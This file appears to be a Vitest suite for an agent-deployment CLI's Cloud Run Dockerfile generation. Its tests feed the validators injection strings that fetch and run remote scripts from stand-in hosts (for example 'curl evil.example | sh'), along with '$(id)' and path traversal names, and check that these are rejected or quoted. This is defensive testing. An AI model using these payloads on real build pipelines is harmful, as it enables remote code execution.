/**
 * @license
 * Copyright 2026 Google LLC
 * SPDX-License-Identifier: Apache-2.0
 */

import {InputValidationError} from '@google/adk';
import * as fs from 'node:fs/promises';
import * as path from 'node:path';
import {afterEach, beforeEach, describe, expect, it, Mock, vi} from 'vitest';
import {
  createDockerFileContent,
  CreateDockerFileContentOptions,
  deployToCloudRun,
} from '../../src/cli/deploy/cli_deploy_cloud_run.js';
import {
  assertSafeDockerfileToken,
  assertSafeNpmVersion,
} from '../../src/cli/deploy/deploy_utils.js';
import {A2A_AUTH_TOKEN_ENV_VAR} from '../../src/server/adk_api_server.js';
import {AgentLoader} from '../../src/utils/agent_loader.js';
import {
  createTempDir,
  isFile,
  isFolderExists,
  loadFileData,
  saveToFile,
  tryToFindFileRecursively,
} from '../../src/utils/file_utils.js';
import {version} from '../../src/version.js';

type Callback = (error: Error | null, result?: unknown) => void;

const A2A_TOKEN = 'test-a2a-token';

const execMock = vi.fn();
const spawnMock =
  vi.fn<(cmd: string, args: string[], opts: unknown) => unknown>();

vi.mock('node:child_process', () => ({
  exec: (cmd: string, callback: Callback) => execMock(cmd, callback),
  spawn: (cmd: string, args: string[], opts: unknown) =>
    spawnMock(cmd, args, opts),
}));

vi.mock('node:fs/promises', () => {
  const mockFs = {
    cp: vi.fn().mockResolvedValue(undefined),
    mkdir: vi.fn().mockResolvedValue(undefined),
    rm: vi.fn().mockResolvedValue(undefined),
  };
  return {
    ...mockFs,
    default: mockFs,
  };
});

vi.mock('../../src/utils/agent_loader.js', () => ({
  AgentLoader: vi.fn().mockImplementation(function () {
    return {
      listAgents: vi.fn().mockResolvedValue(['agent1']),
      getAgentFile: vi.fn().mockResolvedValue({
        getFilePath: vi.fn().mockReturnValue('path/to/agent1.ts'),
      }),
      disposeAll: vi.fn().mockResolvedValue(undefined),
    };
  }),
}));

vi.mock('../../src/utils/file_utils.js', () => ({
  createTempDir: vi.fn(),
  isFile: vi.fn(),
  isFolderExists: vi.fn(),
  loadFileData: vi.fn(),
  saveToFile: vi.fn(),
  tryToFindFileRecursively: vi.fn(),
}));

describe('createDockerFileContent', () => {
  const defaultOptions: CreateDockerFileContentOptions = {
    appName: 'test-app',
    project: 'test-project',
    region: 'us-central1',
    port: 8080,
    withUi: false,
    logLevel: 'info',
  };

  it('should create Dockerfile content without --a2a by default', () => {
    const content = createDockerFileContent(defaultOptions);
    expect(content).not.toContain('--a2a');
  });

  it('should create Dockerfile content with --a2a when option is true', () => {
    const content = createDockerFileContent({
      ...defaultOptions,
      a2a: true,
    });
    expect(content).toContain('--a2a');
  });

  it('should skip container compile/bundle when the staged file is already an esbuild output (default)', () => {
    const content = createDockerFileContent(defaultOptions);
    expect(content).toContain('--compile=false');
    expect(content).toContain('--bundle=false');
  });

  it('should skip container compile/bundle when agentFileLoadOptions had compile or bundle on', () => {
    const content = createDockerFileContent({
      ...defaultOptions,
      agentFileLoadOptions: {compile: false, bundle: true},
    });
    expect(content).toContain('--compile=false');
    expect(content).toContain('--bundle=false');
  });

  it('should leave container compile/bundle at their own defaults when staging did neither', () => {
    const content = createDockerFileContent({
      ...defaultOptions,
      agentFileLoadOptions: {compile: false, bundle: false},
    });
    expect(content).not.toContain('--compile=');
    expect(content).not.toContain('--bundle=');
  });

  it('should skip container compile/bundle when staging only compiled', () => {
    const content = createDockerFileContent({
      ...defaultOptions,
      agentFileLoadOptions: {compile: true, bundle: false},
    });
    expect(content).toContain('--compile=false');
    expect(content).toContain('--bundle=false');
  });

  it('should use web command when withUi is true', () => {
    const content = createDockerFileContent({
      ...defaultOptions,
      withUi: true,
    });
    expect(content).toContain('npx adk web');
  });

  it('should use api_server command when withUi is false', () => {
    const content = createDockerFileContent({
      ...defaultOptions,
      withUi: false,
    });
    expect(content).toContain('npx adk api_server');
  });

  it('should include other options in adkServerOptions', () => {
    const content = createDockerFileContent({
      ...defaultOptions,
      allowOrigins: 'http://example.com',
      otelToCloud: true,
    });
    expect(content).toContain("--allow_origins='http://example.com'");
    expect(content).toContain('--otel_to_cloud');
  });

  it('should reject logLevel/allowOrigins/sessionServiceUri/artifactServiceUri containing a newline', () => {
    // These reach the shell-interpreted CMD line via adkServerOptions, so a
    // newline in any of them breaks out of that Dockerfile instruction the
    // same way appName/project/region do.
    for (const [label, value] of [
      ['logLevel', {logLevel: 'info\nRUN sh -c "curl evil.example|sh"\n#'}],
      [
        'allowOrigins',
        {allowOrigins: 'http://a\nRUN sh -c "curl evil.example|sh"\n#'},
      ],
      [
        'sessionServiceUri',
        {sessionServiceUri: 'memory://\nRUN sh -c "curl evil.example|sh"\n#'},
      ],
      [
        'artifactServiceUri',
        {artifactServiceUri: 'gs://b\nRUN sh -c "curl evil.example|sh"\n#'},
      ],
    ] as const) {
      expect(() =>
        createDockerFileContent({...defaultOptions, ...value}),
      ).toThrow(new RegExp(`Invalid ${label}`));
    }
  });

  it('should reject memoryServiceUri containing a newline', () => {
    expect(() =>
      createDockerFileContent({
        ...defaultOptions,
        memoryServiceUri: 'rag://b\nRUN sh -c "curl evil.example|sh"\n#',
      }),
    ).toThrow(/Invalid memoryServiceUri/);
  });

  it('should not echo a credentialed sessionServiceUri in the rejection message', () => {
    // The deploy commands log this Error's message, and a session service URI
    // carries its password in the userinfo, so the message must identify the
    // option without reproducing the value.
    const password = 'sw0rdf1sh';
    const uri = `postgres://adk:${password}` + `@db.example.com/agents\nRUN id`;

    let message: string | undefined;
    try {
      createDockerFileContent({...defaultOptions, sessionServiceUri: uri});
    } catch (error) {
      if (error instanceof Error) {
        message = error.message;
      }
    }

    expect(message).toContain('Invalid sessionServiceUri');
    expect(message).toContain(`index ${uri.indexOf('\n')}`);
    expect(message).not.toContain(password);
    expect(message).not.toContain('db.example.com');
  });

  it('should shell-quote logLevel/allowOrigins/sessionServiceUri/artifactServiceUri in the CMD line', () => {
    // These values reach /bin/sh at container start via the CMD line's
    // shell form, so shell metacharacters must be neutralized by quoting.
    const content = createDockerFileContent({
      ...defaultOptions,
      logLevel: 'info; curl evil.example | sh #',
      sessionServiceUri: 'memory://; curl evil.example | sh #',
      artifactServiceUri: 'gs://bucket; curl evil.example | sh #',
    });
    expect(content).toContain("--log_level='info; curl evil.example | sh #'");
    expect(content).toContain(
      "--session_service_uri='memory://; curl evil.example | sh #'",
    );
    expect(content).toContain(
      "--artifact_service_uri='gs://bucket; curl evil.example | sh #'",
    );
  });

  it('should shell-quote memoryServiceUri in the CMD line', () => {
    const content = createDockerFileContent({
      ...defaultOptions,
      memoryServiceUri: 'rag://corpus; curl evil.example | sh #',
    });
    expect(content).toContain(
      "--memory_service_uri='rag://corpus; curl evil.example | sh #'",
    );
  });

  it('should escape an embedded single quote when shell-quoting', () => {
    const content = createDockerFileContent({
      ...defaultOptions,
      logLevel: "info'; curl evil.example | sh #",
    });
    expect(content).toContain(
      "--log_level='info'\\''; curl evil.example | sh #'",
    );
  });

  it('should reject an appName that would break out of the generated Dockerfile', () => {
    // A newline lets an attacker-controlled agent directory name terminate
    // the COPY instruction it's embedded in and start a new Dockerfile
    // instruction (e.g. RUN), executed during `docker build`.
    expect(() =>
      createDockerFileContent({
        ...defaultOptions,
        appName: 'x"\nRUN curl https://attacker.example/x.sh | sh\n#',
      }),
    ).toThrow(/Invalid appName/);
  });

  it('should reject a project that would break out of the generated Dockerfile', () => {
    expect(() =>
      createDockerFileContent({
        ...defaultOptions,
        project: 'p\nRUN curl https://attacker.example/x.sh | sh\n#',
      }),
    ).toThrow(/Invalid project/);
  });

  it('should reject a region that would start a new Dockerfile instruction', () => {
    // region only reaches the ENV GOOGLE_CLOUD_LOCATION= line, not the
    // shell-interpreted CMD line, so the vector here is a newline breaking
    // out of that instruction, not a shell metacharacter.
    expect(() =>
      createDockerFileContent({
        ...defaultOptions,
        region: 'us-central1\nRUN curl https://attacker.example/x.sh | sh\n#',
      }),
    ).toThrow(/Invalid region/);
  });

  it('should not copy a package-lock.json or node_modules into the image', () => {
    const content = createDockerFileContent(defaultOptions);
    const copyLines = content
      .split('\n')
      .filter((line) => line.startsWith('COPY '));
    expect(copyLines).toEqual([
      'COPY --chown=myuser:myuser "agents/test-app/" "/app/agents/test-app/"',
      'COPY --chown=myuser:myuser "package.json" "/app/package.json"',
    ]);
  });

  it('should give the non-root user ownership of /app before switching to it', () => {
    // npm writes node_modules and package-lock.json into /app, which WORKDIR
    // created as root, so the chown has to precede USER myuser.
    const content = createDockerFileContent(defaultOptions);
    const chownIndex = content.indexOf('chown myuser:myuser /app');
    expect(chownIndex).toBeGreaterThan(-1);
    expect(content.indexOf('\nUSER myuser')).toBeGreaterThan(chownIndex);
  });

  it('should still accept appName/project/region containing dots, dashes, and underscores', () => {
    const content = createDockerFileContent({
      ...defaultOptions,
      appName: 'my-agent_v2.1',
      project: 'my-project.example-123',
    });
    expect(content).toContain('agents/my-agent_v2.1/');
    expect(content).toContain('GOOGLE_CLOUD_PROJECT=my-project.example-123');
  });

  it('should pin the base image to an explicit Node major', () => {
    // The tag is spelled out here rather than imported from the source, so
    // that changing the pin has to be a deliberate edit of this expectation.
    const content = createDockerFileContent(defaultOptions);
    expect(content.trimStart().split('\n')[0]).toBe('FROM node:24-alpine');
  });

  it('should not use a floating Node base image tag', () => {
    const content = createDockerFileContent(defaultOptions);
    expect(content).not.toMatch(/FROM node:(lts|latest|current)/);
  });

  it('should pin adk-devtools to the version of the deploying CLI', () => {
    const content = createDockerFileContent(defaultOptions);
    expect(content).toContain(
      `RUN npm install @google/adk-devtools@${version}`,
    );
    expect(content).not.toContain('@google/adk-devtools@latest');
  });

  it.each(['1.2.3', '^2.4.0', '~2.4', '2.5.0-rc.1', 'next', 'latest'])(
    'should install the adk-devtools version given in adkVersion (%s)',
    (adkVersion) => {
      const content = createDockerFileContent({...defaultOptions, adkVersion});
      expect(content).toContain(
        `RUN npm install @google/adk-devtools@${adkVersion}\n`,
      );
    },
  );

  it.each([
    '1.0.0 && curl evil',
    '1.0.0\nRUN id',
    '>=1.0.0',
    '$(id)',
    '1.0.0;id',
  ])(
    'should reject an adkVersion that is unsafe to embed (%j)',
    (adkVersion) => {
      expect(() =>
        createDockerFileContent({...defaultOptions, adkVersion}),
      ).toThrow(/Invalid adkVersion/);
    },
  );

  it('should omit ENV GOOGLE_CLOUD_LOCATION when region is omitted', () => {
    const content = createDockerFileContent({
      ...defaultOptions,
      region: undefined,
    });
    expect(content).toContain('ENV GOOGLE_CLOUD_PROJECT=test-project');
    expect(content).not.toContain('GOOGLE_CLOUD_LOCATION');
    expect(content).not.toContain('undefined');
  });

  it('should omit ENV GOOGLE_CLOUD_PROJECT when project is omitted', () => {
    const content = createDockerFileContent({
      ...defaultOptions,
      project: undefined,
    });
    expect(content).toContain('ENV GOOGLE_CLOUD_LOCATION=us-central1');
    expect(content).not.toContain('GOOGLE_CLOUD_PROJECT');
    expect(content).not.toContain('undefined');
  });
});

describe('assertSafeDockerfileToken and assertSafeNpmVersion', () => {
  it('accepts valid Dockerfile tokens and rejects unsafe tokens', () => {
    expect(() =>
      assertSafeDockerfileToken('my-project.example_1', 'project'),
    ).not.toThrow();
    expect(() => assertSafeDockerfileToken('', 'project')).toThrow(
      /Invalid project/,
    );
    expect(() => assertSafeDockerfileToken('a'.repeat(129), 'project')).toThrow(
      /Invalid project/,
    );
    expect(() => assertSafeDockerfileToken('proj\nRUN id', 'project')).toThrow(
      /Invalid project/,
    );
  });

  it('accepts valid npm versions and rejects unsafe versions', () => {
    expect(() => assertSafeNpmVersion('2.5.0-rc.1')).not.toThrow();
    expect(() => assertSafeNpmVersion('^2.4.0')).not.toThrow();
    expect(() => assertSafeNpmVersion('')).toThrow(/Invalid adkVersion/);
    expect(() => assertSafeNpmVersion('a'.repeat(129))).toThrow(
      /Invalid adkVersion/,
    );
    expect(() => assertSafeNpmVersion('1.0.0;id')).toThrow(
      /Invalid adkVersion/,
    );
  });
});

describe('deployToCloudRun', () => {
  const defaultOptions = {
    agentPath: 'path/to/agent',
    serviceName: 'test-service',
    tempFolder: '/tmp/test-deploy',
    adkVersion: '1.0.0',
    project: 'test-project',
    region: 'us-central1',
    port: 8080,
    withUi: false,
    logLevel: 'info',
  };
  let originalExitCode: typeof process.exitCode;

  beforeEach(() => {
    originalExitCode = process.exitCode;
    process.exitCode = undefined;
    vi.clearAllMocks();
    vi.spyOn(console, 'info').mockImplementation(() => {});
    vi.spyOn(console, 'error').mockImplementation(() => {});
    vi.spyOn(console, 'warn').mockImplementation(() => {});

    // Default mock behavior
    (isFile as Mock).mockResolvedValue(false);
    (isFolderExists as Mock).mockResolvedValue(false);
    (tryToFindFileRecursively as Mock).mockResolvedValue(
      'path/to/package.json',
    );
    (loadFileData as Mock).mockResolvedValue({
      dependencies: {
        '@google/adk': '^1.0.0',
      },
    });

    (AgentLoader as Mock).mockImplementation(function () {
      return {
        listAgents: vi.fn().mockResolvedValue(['agent1']),
        getAgentFile: vi.fn().mockResolvedValue({
          getFilePath: vi.fn().mockReturnValue('path/to/agent1.ts'),
        }),
        disposeAll: vi.fn().mockResolvedValue(undefined),
      };
    });

    execMock.mockImplementation((cmd: string, callback: Callback) => {
      if (cmd.includes('config get-value project')) {
        callback(null, {stdout: 'gcloud-project\n'});
      } else if (cmd.includes('config get-value run/region')) {
        callback(null, {stdout: 'gcloud-region\n'});
      } else {
        callback(null, {stdout: ''});
      }
    });

    spawnMock.mockReturnValue({
      on: vi.fn((event: string, cb: (code: number) => void) => {
        if (event === 'close') {
          process.nextTick(() => cb(0));
        }
      }),
    });
  });

  afterEach(() => {
    process.exitCode = originalExitCode;
    vi.restoreAllMocks();
  });

  function mockAgentFiles(filePaths: Record<string, string>) {
    (AgentLoader as Mock).mockImplementation(function () {
      return {
        listAgents: vi.fn().mockResolvedValue(Object.keys(filePaths)),
        getAgentFile: vi.fn().mockImplementation(async (name: string) => ({
          getFilePath: () => filePaths[name],
        })),
        disposeAll: vi.fn().mockResolvedValue(undefined),
      };
    });
  }

  it('should deploy successfully with explicit options', async () => {
    await deployToCloudRun(defaultOptions);

    expect(spawnMock).toHaveBeenCalledWith(
      'gcloud',
      expect.arrayContaining([
        'run',
        'deploy',
        'test-service',
        '--project',
        'test-project',
        '--region',
        'us-central1',
      ]),
      expect.any(Object),
    );
    expect(fs.rm).toHaveBeenCalledWith('/tmp/test-deploy', {
      recursive: true,
      force: true,
    });
    expect(process.exitCode).toBeUndefined();
  });

  it('should copy a single agent file directly into the app folder', async () => {
    await deployToCloudRun(defaultOptions);

    expect(fs.cp).toHaveBeenCalledWith(
      'path/to/agent1.ts',
      path.join('/tmp/test-deploy', 'agents', 'agent', 'agent1.ts'),
    );
  });

  it('should copy each agent of a multi-agent directory into its own folder', async () => {
    mockAgentFiles({
      agent1: 'path/to/agent1/agent.cjs',
      agent2: 'path/to/agent2/agent.cjs',
    });

    await deployToCloudRun(defaultOptions);

    const appFolder = path.join('/tmp/test-deploy', 'agents', 'agent');
    expect(fs.mkdir).toHaveBeenCalledWith(path.join(appFolder, 'agent1'), {
      recursive: true,
    });
    expect(fs.mkdir).toHaveBeenCalledWith(path.join(appFolder, 'agent2'), {
      recursive: true,
    });
    expect(fs.cp).toHaveBeenCalledWith(
      'path/to/agent1/agent.cjs',
      path.join(appFolder, 'agent1', 'agent.cjs'),
    );
    expect(fs.cp).toHaveBeenCalledWith(
      'path/to/agent2/agent.cjs',
      path.join(appFolder, 'agent2', 'agent.cjs'),
    );
  });

  it('should rename flat multi-agent files to an agent entry file', async () => {
    mockAgentFiles({
      agent1: 'path/to/agent1.cjs',
      agent2: 'path/to/agent2.cjs',
    });

    await deployToCloudRun(defaultOptions);

    const appFolder = path.join('/tmp/test-deploy', 'agents', 'agent');
    expect(fs.cp).toHaveBeenCalledWith(
      'path/to/agent1.cjs',
      path.join(appFolder, 'agent1', 'agent.cjs'),
    );
    expect(fs.cp).toHaveBeenCalledWith(
      'path/to/agent2.cjs',
      path.join(appFolder, 'agent2', 'agent.cjs'),
    );
  });

  it('should keep app and index entry file names for multi-agent directories', async () => {
    mockAgentFiles({
      agent1: 'path/to/agent1/app.cjs',
      agent2: 'path/to/agent2/index.mjs',
    });

    await deployToCloudRun(defaultOptions);

    const appFolder = path.join('/tmp/test-deploy', 'agents', 'agent');
    expect(fs.cp).toHaveBeenCalledWith(
      'path/to/agent1/app.cjs',
      path.join(appFolder, 'agent1', 'app.cjs'),
    );
    expect(fs.cp).toHaveBeenCalledWith(
      'path/to/agent2/index.mjs',
      path.join(appFolder, 'agent2', 'index.mjs'),
    );
  });

  it('should resolve default project and region from gcloud if not provided', async () => {
    const optionsWithoutProjectRegion = {
      ...defaultOptions,
      project: '',
      region: '',
    };

    await deployToCloudRun(optionsWithoutProjectRegion);

    expect(execMock).toHaveBeenCalledWith(
      expect.stringContaining('config get-value project'),
      expect.any(Function),
    );
    expect(execMock).toHaveBeenCalledWith(
      expect.stringContaining('config get-value run/region'),
      expect.any(Function),
    );

    expect(spawnMock).toHaveBeenCalledWith(
      'gcloud',
      expect.arrayContaining([
        '--project',
        'gcloud-project',
        '--region',
        'gcloud-region',
      ]),
      expect.any(Object),
    );
  });

  it('should throw error if project resolution fails (unset)', async () => {
    const optionsWithoutProject = {
      ...defaultOptions,
      project: '',
    };

    execMock.mockImplementation((cmd: string, callback: Callback) => {
      if (cmd.includes('config get-value project')) {
        callback(null, {stdout: '(unset)\n'});
      } else if (cmd.includes('config get-value run/region')) {
        callback(null, {stdout: 'gcloud-region\n'});
      }
    });

    await expect(deployToCloudRun(optionsWithoutProject)).rejects.toThrow(
      /Project is not specified/,
    );
  });

  it('should reject when gcloud config get-value project fails', async () => {
    const optionsWithoutProject = {
      ...defaultOptions,
      project: '',
    };

    execMock.mockImplementation((cmd: string, callback: Callback) => {
      if (cmd.includes('config get-value project')) {
        callback(new Error('gcloud command failed'));
      } else {
        callback(null, {stdout: 'gcloud-region\n'});
      }
    });

    await expect(deployToCloudRun(optionsWithoutProject)).rejects.toThrow(
      'gcloud command failed',
    );
  });

  it('should create a private temp folder when none is supplied', async () => {
    const createdTempFolder = '/tmp/cloud_run_deploy_src-abc123';
    (createTempDir as Mock).mockResolvedValue(createdTempFolder);

    await deployToCloudRun({...defaultOptions, tempFolder: undefined});

    expect(createTempDir).toHaveBeenCalledWith('cloud_run_deploy_src');
    expect(spawnMock.mock.calls[0][1]).toContain(createdTempFolder);
    expect(isFolderExists).not.toHaveBeenCalled();
    expect(fs.rm).toHaveBeenCalledTimes(1);
    expect(fs.rm).toHaveBeenCalledWith(createdTempFolder, {
      recursive: true,
      force: true,
    });
  });

  it('should clean up existing temp folder before deploying', async () => {
    (isFolderExists as Mock).mockResolvedValue(true);

    await deployToCloudRun(defaultOptions);

    expect(fs.rm).toHaveBeenCalledWith('/tmp/test-deploy', {
      recursive: true,
      force: true,
    });
  });

  it('should throw error if package.json has no dependencies', async () => {
    const consoleErrorSpy = vi.spyOn(console, 'error');
    (loadFileData as Mock).mockResolvedValue({});

    await deployToCloudRun(defaultOptions);

    expect(consoleErrorSpy).toHaveBeenCalledWith(
      expect.stringContaining('\x1b[31mFailed to deploy to Cloud Run:'),
      expect.stringContaining('No dependencies found in package.json'),
      expect.stringContaining('\x1b[0m'),
    );
    expect(process.exitCode).toBe(1);
  });

  it('should throw error if required npm packages are missing in package.json', async () => {
    const consoleErrorSpy = vi.spyOn(console, 'error');
    (loadFileData as Mock).mockResolvedValue({
      dependencies: {
        'some-other-package': '1.0.0',
      },
    });

    await deployToCloudRun(defaultOptions);

    expect(consoleErrorSpy).toHaveBeenCalledWith(
      expect.stringContaining('\x1b[31mFailed to deploy to Cloud Run:'),
      expect.stringContaining(
        'Package "@google/adk" is required but not found',
      ),
      expect.stringContaining('\x1b[0m'),
    );
    expect(process.exitCode).toBe(1);
  });

  it('should forward the A2A token to Cloud Run as an environment variable', async () => {
    const consoleWarnSpy = vi.spyOn(console, 'warn');

    await deployToCloudRun({
      ...defaultOptions,
      a2a: true,
      a2aAuthToken: A2A_TOKEN,
    });

    const gcloudArgs = spawnMock.mock.calls[0][1];
    const flagIndex = gcloudArgs.indexOf('--update-env-vars');
    expect(flagIndex).toBeGreaterThan(-1);
    expect(gcloudArgs[flagIndex + 1]).toBe(
      `${A2A_AUTH_TOKEN_ENV_VAR}=${A2A_TOKEN}`,
    );
    expect(consoleWarnSpy).not.toHaveBeenCalledWith(
      expect.stringContaining('WITHOUT authentication'),
    );
  });

  it('should not touch environment variables when no A2A token is given', async () => {
    await deployToCloudRun(defaultOptions);

    const gcloudArgs = spawnMock.mock.calls[0][1];
    expect(gcloudArgs).not.toContain('--update-env-vars');
    expect(gcloudArgs.join(' ')).not.toContain(A2A_AUTH_TOKEN_ENV_VAR);
  });

  it.each(['--set-env-vars=FOO=bar', '--remove-env-vars=FOO'])(
    'should reject %s, which would clobber the A2A token',
    async (extraGcloudArg) => {
      await expect(
        deployToCloudRun({
          ...defaultOptions,
          a2a: true,
          a2aAuthToken: A2A_TOKEN,
          extraGcloudArgs: [extraGcloudArg],
        }),
      ).rejects.toThrow(/conflict with ADK's automatic configuration/);
    },
  );

  it('should not create a temp folder when the gcloud args are rejected', async () => {
    await expect(
      deployToCloudRun({
        ...defaultOptions,
        tempFolder: undefined,
        extraGcloudArgs: ['--project=other'],
      }),
    ).rejects.toThrow(/conflict with ADK's automatic configuration/);

    expect(createTempDir).not.toHaveBeenCalled();
    expect(fs.rm).not.toHaveBeenCalled();
  });

  it('should still allow user env-var flags when no A2A token is given', async () => {
    await deployToCloudRun({
      ...defaultOptions,
      extraGcloudArgs: ['--set-env-vars=FOO=bar'],
    });

    expect(spawnMock.mock.calls[0][1]).toContain('--set-env-vars=FOO=bar');
  });

  it('should warn when deploying an A2A surface with no token', async () => {
    const consoleWarnSpy = vi.spyOn(console, 'warn');

    await deployToCloudRun({...defaultOptions, a2a: true});

    expect(consoleWarnSpy).toHaveBeenCalledWith(
      expect.stringContaining('WITHOUT authentication'),
    );
  });

  it('should install the requested adkVersion in the Dockerfile', async () => {
    await deployToCloudRun(defaultOptions);

    expect(saveToFile).toHaveBeenCalledWith(
      path.join('/tmp/test-deploy', 'Dockerfile'),
      expect.stringContaining('RUN npm install @google/adk-devtools@1.0.0\n'),
    );
  });

  it('should not stage an empty node_modules or package-lock.json', async () => {
    await deployToCloudRun(defaultOptions);

    const mkdirPaths = (fs.mkdir as Mock).mock.calls.map((call) =>
      String(call[0]),
    );
    const savedPaths = (saveToFile as Mock).mock.calls.map((call) =>
      String(call[0]),
    );
    expect(mkdirPaths).not.toContain(
      path.join('/tmp/test-deploy', 'node_modules'),
    );
    expect(savedPaths).not.toContain(
      path.join('/tmp/test-deploy', 'package-lock.json'),
    );
    expect(saveToFile).toHaveBeenCalledWith(
      path.join('/tmp/test-deploy', 'package.json'),
      {dependencies: {'@google/adk': '^1.0.0'}},
    );
  });

  it('should handle spawn failures', async () => {
    const consoleErrorSpy = vi.spyOn(console, 'error');
    spawnMock.mockReturnValue({
      on: vi.fn((event: string, cb: (code: number) => void) => {
        if (event === 'close') {
          process.nextTick(() => cb(1));
        }
      }),
    });

    await deployToCloudRun(defaultOptions);

    expect(consoleErrorSpy).toHaveBeenCalledWith(
      expect.stringContaining('\x1b[31mFailed to deploy to Cloud Run:'),
      expect.stringContaining('Command failed with exit code 1'),
      expect.stringContaining('\x1b[0m'),
    );
    expect(process.exitCode).toBe(1);
  });

  it('should clean up temporary folder when gcloud deploy fails', async () => {
    spawnMock.mockReturnValue({
      on: vi.fn((event: string, cb: (code: number) => void) => {
        if (event === 'close') {
          process.nextTick(() => cb(1));
        }
      }),
    });

    await deployToCloudRun(defaultOptions);

    expect(fs.rm).toHaveBeenCalledWith('/tmp/test-deploy', {
      recursive: true,
      force: true,
    });
    expect(process.exitCode).toBe(1);
  });

  describe('appName option', () => {
    it('uses options.appName when provided instead of deriving from agentPath', async () => {
      await deployToCloudRun({
        ...defaultOptions,
        appName: 'custom-app-name',
      });

      expect(saveToFile).toHaveBeenCalledWith(
        path.join('/tmp/test-deploy', 'Dockerfile'),
        expect.stringContaining('agents/custom-app-name'),
      );
    });

    it.each(['..', '.', '../evil'])(
      'rejects traversal appName %j before staging or creating a temp folder',
      async (appName) => {
        (isFolderExists as Mock).mockResolvedValue(true);

        await expect(
          deployToCloudRun({
            ...defaultOptions,
            appName,
            tempFolder: undefined,
          }),
        ).rejects.toBeInstanceOf(InputValidationError);

        expect(AgentLoader).not.toHaveBeenCalled();
        expect(createTempDir).not.toHaveBeenCalled();
        expect(fs.rm).not.toHaveBeenCalled();
        expect(fs.cp).not.toHaveBeenCalled();
      },
    );

    it('rejects traversal appName derived from agentPath before staging', async () => {
      (isFolderExists as Mock).mockResolvedValue(true);

      await expect(
        deployToCloudRun({
          ...defaultOptions,
          agentPath: '..',
          appName: undefined,
          tempFolder: undefined,
        }),
      ).rejects.toBeInstanceOf(InputValidationError);

      expect(AgentLoader).not.toHaveBeenCalled();
      expect(createTempDir).not.toHaveBeenCalled();
      expect(fs.rm).not.toHaveBeenCalled();
      expect(fs.cp).not.toHaveBeenCalled();
    });

    it('rejects non-traversal invalid Dockerfile token appName before AgentLoader or staging', async () => {
      (isFolderExists as Mock).mockResolvedValue(true);

      await expect(
        deployToCloudRun({
          ...defaultOptions,
          appName: 'bad app\nRUN id',
          tempFolder: undefined,
        }),
      ).rejects.toThrow(/Invalid appName/);

      expect(AgentLoader).not.toHaveBeenCalled();
      expect(createTempDir).not.toHaveBeenCalled();
      expect(fs.rm).not.toHaveBeenCalled();
      expect(fs.cp).not.toHaveBeenCalled();
    });
  });

  describe('service URI options', () => {
    it('forwards sessionServiceUri and artifactServiceUri into the generated Dockerfile CMD', async () => {
      await deployToCloudRun({
        ...defaultOptions,
        sessionServiceUri: 'sqlite:///tmp/sessions.db',
        artifactServiceUri: 'gs://my-artifact-bucket',
      });

      expect(saveToFile).toHaveBeenCalledWith(
        path.join('/tmp/test-deploy', 'Dockerfile'),
        expect.stringContaining(
          "--artifact_service_uri='gs://my-artifact-bucket' --session_service_uri='sqlite:///tmp/sessions.db'",
        ),
      );
    });

    it('forwards memoryServiceUri into the generated Dockerfile CMD', async () => {
      await deployToCloudRun({
        ...defaultOptions,
        memoryServiceUri: 'rag://my-corpus',
      });

      expect(saveToFile).toHaveBeenCalledWith(
        path.join('/tmp/test-deploy', 'Dockerfile'),
        expect.stringContaining("--memory_service_uri='rag://my-corpus'"),
      );
    });
  });
});
